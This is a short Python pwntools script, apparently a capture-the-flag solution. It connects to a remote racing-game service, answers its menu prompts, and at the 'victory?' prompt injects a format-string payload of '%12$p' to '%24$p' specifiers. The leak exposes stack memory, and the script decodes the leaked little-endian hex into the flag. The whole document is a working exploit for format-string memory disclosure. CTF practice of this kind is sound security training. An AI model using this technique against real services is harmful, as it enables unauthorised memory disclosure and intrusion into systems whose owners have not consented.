from pwn import *

IP = "" # Use this for IP
HOST = "" # Use this for HOST
conn = remote(IP, HOST)

def exploit():
    # Create the payload
	p = "@"
	for i in range(12, 25):
		p += "%{}$p".format(i)
	p += "#"

    # Default inputs
	conn.sendlineafter(b'Name', b'Test')
	conn.sendlineafter(b'Nickname', b'Test')
	conn.sendlineafter(b'selection', b'2')
	conn.sendlineafter(b'car', b'1')
	conn.sendlineafter(b'Circuit', b'2')
	conn.sendlineafter(b'victory?', p) # Insert the payload.

    # Receive the answer in hex.
	conn.recvuntil("@")
	result = conn.recvuntil(b"#").strip(b"#")
	conn.close()
	return result

def get_flag(winner_price: str):
	flag = ""
	for char in winner_price.split(b"0x"):
		# If a char is empty, continue with the next one.
		if char == "":
			break
		tmp = ""
		for i in range(len(char) // 2):
			# Transform hexadecimal into char.
			tmp += chr(int(char[i * 2 : i * 2 + 2], 16))
		# Apply reverse on temp.
		flag += tmp[::-1]
	print(flag)
	

if __name__ == '__main__':
	flag = exploit()
	get_flag(flag)